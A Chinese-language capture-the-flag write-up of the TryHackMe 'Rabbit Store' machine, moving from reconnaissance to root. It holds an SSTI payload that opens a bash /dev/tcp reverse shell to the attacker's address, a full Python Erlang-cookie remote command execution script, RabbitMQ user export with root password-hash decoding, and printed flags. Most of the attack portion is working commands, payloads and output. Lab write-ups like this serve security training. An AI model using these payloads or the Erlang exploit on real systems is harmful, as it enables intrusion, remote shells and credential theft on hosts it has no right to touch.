---
date: 2025-03-04T15:42:58+08:00
title : 'TryHackMe-Rabbit Store'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap -sVC -O 10.10.196.137 -p 22,80,4369,25672 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-04 08:17 EST
Nmap scan report for 10.10.196.137
Host is up (0.43s latency).

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3f:da:55:0b:b3:a9:3b:09:5f:b1:db:53:5e:0b:ef:e2 (ECDSA)
|_  256 b7:d3:2e:a7:08:91:66:6b:30:d2:0c:f7:90:cf:9a:f4 (ED25519)
80/tcp    open  http    Apache httpd 2.4.52
|_http-title: Did not follow redirect to http://cloudsite.thm/
|_http-server-header: Apache/2.4.52 (Ubuntu)
4369/tcp  open  epmd    Erlang Port Mapper Daemon
| epmd-info:
|   epmd_port: 4369
|   nodes:
|_    rabbit: 25672
25672/tcp open  unknown
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Linux 4.15 (99%), Linux 3.2 - 4.14 (96%), Linux 4.15 - 5.19 (96%), Linux 2.6.32 - 3.10 (96%), Linux 5.4 (95%), Linux 2.6.32 - 3.5 (94%), Linux 2.6.32 - 3.13 (94%), Linux 5.0 - 5.14 (94%), Android 9 - 10 (Linux 4.9 - 4.14) (93%), Android 10 - 12 (Linux 4.14 - 4.19) (93%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 5 hops
Service Info: Host: 127.0.1.1; OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 172.68 seconds
```

![截图 1](assets/001.png)

```text
$ wfuzz --hw 26 -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://cloudsite.thm/ -H "Host:FUZZ.cloudsite.thm"
000000479:   200        262 L    501 W      9039 Ch     "storage"
```

![截图 2](assets/002.png)

注册一下

```text
dingtom23@d.d
P@ssw0rd!
```

![截图 3](assets/003.png)

![截图 4](assets/004.png)

![截图 5](assets/005.png)

我们研究一下之前的包

![截图 6](assets/006.png)

我们尝试伪造一下 JWT 令牌

![截图 7](assets/007.png)

```text
POST /api/register HTTP/1.1
Host: storage.cloudsite.thm
Content-Length: 72
Accept-Language: zh-CN,zh;q=0.9
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://storage.cloudsite.thm
Referer: http://storage.cloudsite.thm/register.html
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

{"email":"test@t.t","password":"P@ssw0rd!",
"subscription": "active"
}
```

登录进去之后可以看到有两种上传方式

![截图 8](assets/008.png)

```text
$ gobuster fuzz -u http://storage.cloudsite.thm/api/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-small.txt --random-agent -H 'Cookie: jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6InRlc3RAdC50Iiwic3Vic2NyaXB0aW9uIjoiYWN0aXZlIiwiaWF0IjoxNzQxMDk2NDA1LCJleHAiOjE3NDExMDAwMDV9.OWg1Q4_2pfLKAPaqHLqtRPMAuraoRbbGKFv_qKO9SpY' -b 404
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://storage.cloudsite.thm/api/FUZZ
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-small.txt
[+] Excluded Status codes:   404
[+] User Agent:              Opera/9.61 (Windows NT 6.0; U; http://lucideer.com; en-GB) Presto/2.1.1
[+] Timeout:                 10s
===============================================================
Starting gobuster in fuzzing mode
===============================================================
Found: [Status=405] [Length=36] [Word=login] http://storage.cloudsite.thm/api/login

Found: [Status=405] [Length=36] [Word=register] http://storage.cloudsite.thm/api/register

Found: [Status=403] [Length=27] [Word=docs] http://storage.cloudsite.thm/api/docs

Found: [Status=200] [Length=2] [Word=uploads] http://storage.cloudsite.thm/api/uploads

Found: [Status=405] [Length=36] [Word=Login] http://storage.cloudsite.thm/api/Login

Found: [Status=403] [Length=27] [Word=Docs] http://storage.cloudsite.thm/api/Docs

Found: [Status=405] [Length=36] [Word=Register] http://storage.cloudsite.thm/api/Register

$ curl ' http://storage.cloudsite.thm/api/docs' -H 'Cookie: jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6InRlc3RAdC50Iiwic3Vic2NyaXB0aW9uIjoiYWN0aXZlIiwiaWF0IjoxNzQxMTQ5NDc5LCJleHAiOjE3NDExNTMwNzl9.s9Adh5-Ww4Ym5dqZ9mnRoxzWj3ESJrIFiDBe67EKUuA'
{"message":"Access denied"}
```

![截图 9](assets/009.png)

![截图 10](assets/010.png)

爆破一下内部服务

![截图 11](assets/011.png)

发现 3000 端口开放

![截图 12](assets/012.png)

```text
$ curl ' http://storage.cloudsite.thm/api/uploads/e4e8237d-7e13-4586-aef8-40e59783a0f6' -H 'Cookie: jwt=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJlbWFpbCI6InRlc3RAdC50Iiwic3Vic2NyaXB0aW9uIjoiYWN0aXZlIiwiaWF0IjoxNzQxMTQ5NDc5LCJleHAiOjE3NDExNTMwNzl9.s9Adh5-Ww4Ym5dqZ9mnRoxzWj3ESJrIFiDBe67EKUuA'
Endpoints Perfectly Completed

POST Requests:
/api/register - For registering user
/api/login - For loggin in the user
/api/upload - For uploading files
/api/store-url - For uploadion files via url
/api/fetch_messeges_from_chatbot - Currently, the chatbot is under development. Once development is complete, it will be used in the future.

GET Requests:
/api/uploads/filename - To view the uploaded files
/dashboard/inactive - Dashboard for inactive user
/dashboard/active - Dashboard for active user

Note: All requests to this endpoint are sent in JSON format.
```

![截图 13](assets/013.png)

有 SSTI 注入点

![截图 14](assets/014.png)

```text
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

![截图 15](assets/015.png)

```text
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('bash -c "bash -i >& /dev/tcp/10.17.44.13/1234 0>&1"').read() }}

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [10.17.44.13] from (UNKNOWN) [10.10.66.120] 33536
bash: cannot set terminal process group (605): Inappropriate ioctl for device
bash: no job control in this shell
azrael@forge:~/chatbotServer$ id
uid=1000(azrael) gid=1000(azrael) groups=1000(azrael)

azrael@forge:~$ cat user.txt
98d3a30fa86523c580144d317be0c47e

azrael@forge:~$ ./pspy64
...
2025/03/05 05:16:04 CMD: UID=0     PID=1      | /sbin/init auto automatic-ubiquity noprompt
2025/03/05 05:16:12 CMD: UID=124   PID=3582   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:16:12 CMD: UID=124   PID=3583   |
2025/03/05 05:16:20 CMD: UID=1000  PID=3584   | ls -la
2025/03/05 05:16:22 CMD: UID=124   PID=3585   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:16:22 CMD: UID=124   PID=3586   | /bin/sh -s unix:cmd
2025/03/05 05:16:22 CMD: UID=1000  PID=3587   |
2025/03/05 05:16:32 CMD: UID=124   PID=3588   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:16:34 CMD: UID=1000  PID=3591   | -bash
2025/03/05 05:16:35 CMD: UID=1000  PID=3592   | ls --color=auto -la
2025/03/05 05:16:38 CMD: UID=1000  PID=3593   | cat V
2025/03/05 05:16:42 CMD: UID=124   PID=3594   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:16:42 CMD: UID=124   PID=3595   | /bin/sh -s unix:cmd
2025/03/05 05:16:45 CMD: UID=1000  PID=3596   | -bash
2025/03/05 05:16:47 CMD: UID=124   PID=3597   | /bin/sh /usr/lib/erlang/bin/erl -boot no_dot_erlang -sname epmd-starter-444256529 -noinput -s erlang halt
2025/03/05 05:16:47 CMD: UID=124   PID=3598   | /bin/sh /usr/lib/erlang/bin/erl -boot no_dot_erlang -sname epmd-starter-444256529 -noinput -s erlang halt
2025/03/05 05:16:47 CMD: UID=124   PID=3600   | /bin/sh /usr/lib/erlang/bin/erl -boot no_dot_erlang -sname epmd-starter-444256529 -noinput -s erlang halt
2025/03/05 05:16:47 CMD: UID=124   PID=3601   | /usr/lib/erlang/erts-12.2.1/bin/erlexec -boot no_dot_erlang -sname epmd-starter-444256529 -noinput -s erlang halt
2025/03/05 05:16:47 CMD: UID=124   PID=3602   |
2025/03/05 05:16:47 CMD: UID=124   PID=3604   | /usr/lib/erlang/erts-12.2.1/bin/epmd -daemon
2025/03/05 05:16:47 CMD: UID=124   PID=3603   |
2025/03/05 05:16:47 CMD: UID=124   PID=3608   | /usr/lib/erlang/erts-12.2.1/bin/beam.smp -- -root /usr/lib/erlang -progname erl -- -home /var/lib/rabbitmq -- -boot no_dot_erlang -sname epmd-starter-444256529 -noshell -noinput -s erlang halt
2025/03/05 05:16:48 CMD: UID=124   PID=3625   | sh -c exec inet_gethost 4
2025/03/05 05:16:48 CMD: UID=124   PID=3626   | inet_gethost 4
2025/03/05 05:16:52 CMD: UID=124   PID=3627   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:16:52 CMD: UID=124   PID=3628   | /bin/sh -s unix:cmd
2025/03/05 05:16:55 CMD: UID=1000  PID=3629   | -bash
2025/03/05 05:16:55 CMD: UID=0     PID=3630   | /sbin/modprobe -q -- net-pf-16-proto-4-type-2
2025/03/05 05:16:55 CMD: UID=0     PID=3631   | /lib/systemd/systemd-udevd
2025/03/05 05:16:55 CMD: UID=0     PID=3632   | /sbin/modprobe -q -- net-pf-16-proto-4-type-2-17
2025/03/05 05:16:55 CMD: UID=0     PID=3633   |
2025/03/05 05:17:01 CMD: UID=0     PID=3634   | /usr/sbin/CRON -f -P
2025/03/05 05:17:01 CMD: UID=0     PID=3636   | run-parts --report /etc/cron.hourly
2025/03/05 05:17:01 CMD: UID=0     PID=3635   | /bin/sh -c    cd / && run-parts --report /etc/cron.hourly
2025/03/05 05:17:02 CMD: UID=124   PID=3637   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:17:02 CMD: UID=124   PID=3638   | /usr/bin/df -kP /var/lib/rabbitmq/mnesia/rabbit@forge
2025/03/05 05:17:12 CMD: UID=124   PID=3639   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:17:12 CMD: UID=124   PID=3640   | /usr/bin/df -kP /var/lib/rabbitmq/mnesia/rabbit@forge
2025/03/05 05:17:22 CMD: UID=124   PID=3641   | erl_child_setup 65536
2025/03/05 05:17:22 CMD: UID=124   PID=3642   |
2025/03/05 05:17:32 CMD: UID=124   PID=3643   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:17:32 CMD: UID=124   PID=3644   | /bin/sh -s unix:cmd
2025/03/05 05:17:42 CMD: UID=124   PID=3645   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:17:42 CMD: UID=124   PID=3646   | /bin/sh -s unix:cmd
2025/03/05 05:17:48 CMD: UID=124   PID=3648   | /bin/sh /usr/lib/erlang/bin/erl -boot no_dot_erlang -sname epmd-starter-221703252 -noinput -s erlang halt
2025/03/05 05:17:48 CMD: UID=124   PID=3649   | /bin/sh /usr/lib/erlang/bin/erl -boot no_dot_erlang -sname epmd-starter-221703252 -noinput -s erlang halt
2025/03/05 05:17:48 CMD: UID=124   PID=3651   | sed s/.*\///
2025/03/05 05:17:48 CMD: UID=124   PID=3650   |
2025/03/05 05:17:48 CMD: UID=124   PID=3652   | /usr/lib/erlang/erts-12.2.1/bin/erlexec -boot no_dot_erlang -sname epmd-starter-221703252 -noinput -s erlang halt
2025/03/05 05:17:48 CMD: UID=124   PID=3653   |
2025/03/05 05:17:48 CMD: UID=124   PID=3655   | /usr/lib/erlang/erts-12.2.1/bin/epmd -daemon
2025/03/05 05:17:48 CMD: UID=124   PID=3654   | /usr/lib/erlang/erts-12.2.1/bin/epmd -daemon
2025/03/05 05:17:48 CMD: UID=124   PID=3659   | /usr/lib/erlang/erts-12.2.1/bin/beam.smp -- -root /usr/lib/erlang -progname erl -- -home /var/lib/rabbitmq -- -boot no_dot_erlang -sname epmd-starter-221703252 -noshell -noinput -s erlang halt
2025/03/05 05:17:49 CMD: UID=124   PID=3676   | erl_child_setup 65536
2025/03/05 05:17:49 CMD: UID=124   PID=3677   | inet_gethost 4
2025/03/05 05:17:52 CMD: UID=124   PID=3678   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:17:52 CMD: UID=124   PID=3679   | /bin/sh -s unix:cmd
2025/03/05 05:18:02 CMD: UID=124   PID=3680   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:18:02 CMD: UID=124   PID=3681   | /bin/sh -s unix:cmd
2025/03/05 05:18:12 CMD: UID=124   PID=3682   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:18:12 CMD: UID=124   PID=3683   | /bin/sh -s unix:cmd
2025/03/05 05:18:22 CMD: UID=124   PID=3684   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:18:22 CMD: UID=124   PID=3685   | /bin/sh -s unix:cmd
2025/03/05 05:18:32 CMD: UID=124   PID=3688   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:18:32 CMD: UID=124   PID=3689   | /bin/sh -s unix:cmd
2025/03/05 05:18:42 CMD: UID=124   PID=3690   | sh -c exec /bin/sh -s unix:cmd
2025/03/05 05:18:42 CMD: UID=124   PID=3691   | /usr/bin/df -kP /var/lib/rabbitmq/mnesia/rabbit@forge
2025/03/05 05:18:49 CMD: UID=124   PID=3692   | erl_child_setup 65536
2025/03/05 05:18:49 CMD: UID=124   PID=3693   | /bin/sh /usr/lib/erlang/bin/erl -boot no_dot_erlang -sname epmd-starter-393000779 -noinput -s erlang halt
2025/03/05 05:18:49 CMD: UID=124   PID=3695   | sed s/.*\///
...
```

它可能与 RabbitMQ 和 Erlang 有关。RabbitMQ 是一个开源消息代理，它使应用程序能够使用基于队列的消息收发系统进行通信，支持 AMQP 等多种协议。它用于分布式系统、事件驱动型架构和微服务，以高效解耦和扩展工作负载。

```text
azrael@forge:~$ cat /etc/passwd | grep rabbitmq
rabbitmq:x:124:131:RabbitMQ messaging server,,,:/var/lib/rabbitmq:/usr/sbin/nologin

azrael@forge:/var/lib/rabbitmq$ ls -la
total 896
drwxr-xr-x  5 rabbitmq rabbitmq   4096 Sep 12 00:32 .
drwxr-xr-x 45 root     root       4096 Sep 20 19:11 ..
drwxr-x---  3 rabbitmq rabbitmq   4096 Aug 15  2024 config
-r-----r--  1 rabbitmq rabbitmq     16 Mar  5 04:33 .erlang.cookie
-rw-r-----  1 rabbitmq rabbitmq 889366 Mar  5 04:33 erl_crash.dump
drwxr-x---  4 rabbitmq rabbitmq   4096 Mar  5 04:34 mnesia
-rw-r-----  1 rabbitmq rabbitmq      0 Sep 12 00:33 nc
drwxr-x---  2 rabbitmq rabbitmq   4096 Jul 18  2024 schema

azrael@forge:/var/lib/rabbitmq$ cat .erlang.cookie
8DxWKECevWDFjNNM

shell-erldp2.py
#!/usr/bin/env python2

from struct import pack, unpack
from cStringIO import StringIO
from socket import socket, AF_INET, SOCK_STREAM, SHUT_RDWR
from hashlib import md5
from binascii import hexlify, unhexlify
from random import choice
from string import ascii_uppercase
import sys
import argparse
import erlang as erl

def rand_id(n=6):
  return ''.join([choice(ascii_uppercase) for c in range(n)]) + '@nowhere'

parser = argparse.ArgumentParser(description='Execute shell command through Erlang distribution protocol')

parser.add_argument('target', action='store', type=str, help='Erlang node address or FQDN')
parser.add_argument('port', action='store', type=int, help='Erlang node TCP port')
parser.add_argument('cookie', action='store', type=str, help='Erlang cookie')
parser.add_argument('--verbose', action='store_true', help='Output decode Erlang binary term format received')
parser.add_argument('--challenge', type=int, default=0, help='Set client challenge value')
parser.add_argument('cmd', default=None, nargs='?', action='store', type=str, help='Shell command to execute, defaults to interactive shell')

args = parser.parse_args()

name = rand_id()

sock = socket(AF_INET, SOCK_STREAM, 0)
assert(sock)

sock.connect((args.target, args.port))

def send_name(name):
  FLAGS = (
    0x7499c +
    0x01000600 # HANDSHAKE_23|BIT_BINARIES|EXPORT_PTR_TAG
  )
  return pack('!HcQIH', 15 + len(name), 'N', FLAGS, 0xdeadbeef, len(name)) + name

sock.sendall(send_name(name))

data = sock.recv(5)
assert(data == '\x00\x03\x73\x6f\x6b')

data = sock.recv(4096)
(length, tag, flags, challenge, creation, nlen) = unpack('!HcQIIH', data[:21])
assert(tag == 'N')
assert(nlen + 19 == length)
challenge = '%u' % challenge

def send_challenge_reply(cookie, challenge):
  m = md5()
  m.update(cookie)
  m.update(challenge)
  response = m.digest()
  return pack('!HcI', len(response)+5, 'r', args.challenge) + response

sock.sendall(send_challenge_reply(args.cookie, challenge))


data = sock.recv(3)
if len(data) == 0:
  print('wrong cookie, auth unsuccessful')
  sys.exit(1)
else:
  assert(data == '\x00\x11\x61')
  digest = sock.recv(16)
  assert(len(digest) == 16)

print('[*] authenticated onto victim')


# Protocol between connected nodes is based on pre 5.7.2 format
def erl_dist_recv(f):
  hdr = f.recv(4)
  if len(hdr) != 4: return
  (length,) = unpack('!I', hdr)
  data = f.recv(length)
  if len(data) != length: return

  # Remove 0x70 from the head of the stream
  data = data[1:]

  print("Received data to parse: %s" % data)  # Logging the raw data

  while data:
    try:
      (parsed, term) = erl.binary_to_term(data)
      if parsed <= 0:
        print('Failed to parse Erlang term, raw data: %s' % data)
        break
    except erl.ParseException as e:
      print('ParseException occurred: %s. Data: %s' % (str(e), data))
      break

    print("Parsed term: %s" % str(term))  # Log parsed term for debugging

    yield term
    data = data[parsed:]


def encode_string(name, type=0x64):
  return pack('!BH', type, len(name)) + name

def send_cmd_old(name, cmd):
  data = (unhexlify('70836804610667') +
    encode_string(name) +
    unhexlify('0000000300000000006400006400037265') +
    unhexlify('7883680267') +
    encode_string(name) +
    unhexlify('0000000300000000006805') +
    encode_string('call') +
    encode_string('os') +
    encode_string('cmd') +
    unhexlify('6c00000001') +
    encode_string(cmd, 0x6b) +
    unhexlify('6a') +
    encode_string('user'))

  return pack('!I', len(data)) + data


def send_cmd(name, cmd):
  # REG_SEND control message
  ctrl_msg = (6,
    erl.OtpErlangPid(erl.OtpErlangAtom(name), '\x00\x00\x00\x03', '\x00\x00\x00\x00', '\x00'),
    erl.OtpErlangAtom(''),
    erl.OtpErlangAtom('rex'))
  msg = (
    erl.OtpErlangPid(erl.OtpErlangAtom(name), '\x00\x00\x00\x03', '\x00\x00\x00\x00', '\x00'),
    (
      erl.OtpErlangAtom('call'),
      erl.OtpErlangAtom('os'),
      erl.OtpErlangAtom('cmd'),
      [cmd],
      erl.OtpErlangAtom('user')
    ))

  new_data = '\x70' + erl.term_to_binary(ctrl_msg) + erl.term_to_binary(msg)

  print("Sending command data: %s" % new_data)  # Log the command being sent

  return pack('!I', len(new_data)) + new_data

def recv_reply(f):
  terms = [t for t in erl_dist_recv(f)]
  if args.verbose:
    print('\nReceived terms: %r' % (terms))

  if len(terms) < 2:
    print("Error: Unexpected number of terms received")
    return None

  answer = terms[1]
  if len(answer) != 2:
    print("Error: Unexpected structure in answer")
    return None

  return answer[1]


if not args.cmd:
  while True:
    try:
      cmd = raw_input('%s:%d $ ' % (args.target, args.port))
    except EOFError:
      print('')
      break

    sock.sendall(send_cmd(name, cmd))

    reply = recv_reply(sock)
    if reply:
      sys.stdout.write(reply)
    else:
      print("Failed to receive a valid reply")

else:
  sock.sendall(send_cmd(name, args.cmd))

  reply = recv_reply(sock)
  if reply:
    sys.stdout.write(reply)
  else:
    print("Failed to receive a valid reply")


print('[*] disconnecting from victim')
sock.close(

$ python2 shell-erldp2.py 10.10.66.120 25672 8DxWKECevWDFjNNM
'bash -c "bash -i >& /dev/tcp/10.17.44.13/1234 0>&1"'
[*] authenticated onto victim
Sending command data: p hagsPXFZKW@nowheressrex hgsPXFZKW@nowherehscallsosscmdlk3bash -c "bash -i >& /dev/tcp/10.17.44.13/1234 0>&1"jsuser

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [10.17.44.13] from (UNKNOWN) [10.10.66.120] 44562
bash: cannot set terminal process group (5180): Inappropriate ioctl for device
bash: no job control in this shell
rabbitmq@forge:~$ id
uid=124(rabbitmq) gid=131(rabbitmq) groups=131(rabbitmq)
```

![截图 16](assets/016.png)

```text
https://www.rabbitmq.com/docs/definitions

rabbitmq@forge:~$ chmod 400 .erlang.cookie

rabbitmq@forge:~$ rabbitmqctl list_users
Listing users ...
user    tags
The password for the root user is the SHA-256 hashed value of the RabbitMQ root user's password. Please don't attempt to crack SHA-256. []
root    [administrator]

rabbitmqctl add_user dingtom dingtom
rabbitmqctl set_permissions -p / dingtom ".*" ".*" ".*"
rabbitmqctl set_user_tags dingtom administrator
rabbitmqadmin export  rabbit.definitions.json -u dingtom -p dingtom
rabbitmq@forge:~$ cat rabbit.definitions.json
{"rabbit_version":"3.9.13","rabbitmq_version":"3.9.13","product_name":"RabbitMQ","product_version":"3.9.13","users":[{"name":"dingtom","password_hash":"xIEyH3+rls1Uh6hs2vq++Goqv8XnvvJo3w4ro2L0NDVWH4G/","hashing_algorithm":"rabbit_password_hashing_sha256","tags":["administrator"],"limits":{}},{"name":"The password for the root user is the SHA-256 hashed value of the RabbitMQ root user's password. Please don't attempt to crack SHA-256.","password_hash":"vyf4qvKLpShONYgEiNc6xT/5rLq+23A2RuuhEZ8N10kyN34K","hashing_algorithm":"rabbit_password_hashing_sha256","tags":[],"limits":{}},{"name":"root","password_hash":"49e6hSldHRaiYX329+ZjBSf/Lx67XEOz9uxhSBHtGU+YBzWF","hashing_algorithm":"rabbit_password_hashing_sha256","tags":["administrator"],"limits":{}}],"vhosts":[{"name":"/"}],"permissions":[{"user":"dingtom","vhost":"/","configure":".*","write":".*","read":".*"},{"user":"root","vhost":"/","configure":".*","write":".*","read":".*"}],"topic_permissions":[{"user":"root","vhost":"/","exchange":"","write":".*","read":".*"}],"parameters":[],"global_parameters":[{"name":"cluster_name","value":"rabbit@forge"},{"name":"internal_cluster_id","value":"rabbitmq-cluster-id-JVvInsfJs-N_wll9ptLLoQ"}],"policies":[],"queues":[{"name":"tasks","vhost":"/","durable":true,"auto_delete":false,"arguments":{}}],"exchanges":[],"bindings":[]}

$ cat decode.py

import hashlib
import binascii

hash = '49e6hSldHRaiYX329+ZjBSf/Lx67XEOz9uxhSBHtGU+YBzWF'
def decode_rabbit_password_hash(password_hash):
    password_hash = binascii.a2b_base64(password_hash)
    decoded_hash = password_hash.hex()
    return decoded_hash[0:8], decoded_hash[8:]
print(decode_rabbit_password_hash(hash))

$ python3 decode.py
('e3d7ba85', '295d1d16a2617df6f7e6630527ff2f1ebb5c43b3f6ec614811ed194f98073585')

azrael@forge:/var/lib/rabbitmq$ su
Password: 295d1d16a2617df6f7e6630527ff2f1ebb5c43b3f6ec614811ed194f98073585

root@forge:~# cat root.txt
eabf7a0b05d3f2028f3e0465d2fd0852
```

原页链接（显示文字与地址不同）

```text
http://storage.cloudsite.thm/api/FUZZ%20-w%20/usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-small.txt
```
